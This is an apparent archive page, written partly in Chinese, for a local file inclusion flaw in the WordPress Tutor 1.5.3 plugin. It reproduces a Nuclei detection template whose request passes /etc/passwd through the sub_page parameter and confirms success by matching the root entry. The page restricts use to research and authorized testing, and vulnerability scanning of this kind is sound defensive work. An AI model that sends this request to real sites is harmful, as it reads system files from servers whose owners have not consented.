---
title: 'wp-tutor-lfi: WordPress tutor 1.5.3 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress tutor 1.5.3
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-tutor-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Z0VCndY4x_p14Dg_x3zmq1Yxmprg9j2LOU6A4T0MPSFGVIPSXceA5qwo6n6KuZxz3fDJ6KA6H7NL4tFwnNOcI43AJOc15v4ArCgGEfOtOg
references:
- https://www.exploit-db.com/exploits/48058
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-tutor-lfi.yaml
- https://exploit-collector.rssing.com/chan-69772403/all_p436.html
- https://sploitus.com/exploit?id=PACKETSTORM:156310
- https://wpscan.com/vulnerability/20f3e63a-31d8-49a0-b4ef-209749feff5c/
---

# wp-tutor-lfi: WordPress tutor 1.5.3 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z0VCndY4x_p14Dg_x3zmq1Yxmprg9j2LOU6A4T0MPSFGVIPSXceA5qwo6n6KuZxz3fDJ6KA6H7NL4tFwnNOcI43AJOc15v4ArCgGEfOtOg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress tutor 1.5.3
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress tutor.1.5.3 is vulnerable to local file inclusion.

## PoC

```yaml
id: wp-tutor-lfi

info:
  name: WordPress tutor 1.5.3 - Local File Inclusion
  author: 0x240x23elu
  severity: high
  description: WordPress tutor.1.5.3 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/48058
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,lfi,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/tutor/views/pages/instructors.php?sub_page=/etc/passwd"

    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
        part: body
# digest: 4b0a004830460221008312386d728a3ce9c89a568f06fa79ef13fef90d099bc5f8e15360af58aed5a1022100abac0db59fb1b4692e2735434427e666f1cc0d34d6180ee5ad32d87ff4ac8ca6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-tutor-lfi-wordpress-tutor-1-5-3-local-file-inclusion.yaml`](../../pocs/2025/2025_wp-tutor-lfi-wordpress-tutor-1-5-3-local-file-inclusion.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/48058
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-tutor-lfi.yaml
- https://exploit-collector.rssing.com/chan-69772403/all_p436.html
- https://sploitus.com/exploit?id=PACKETSTORM:156310
- https://wpscan.com/vulnerability/20f3e63a-31d8-49a0-b4ef-209749feff5c/
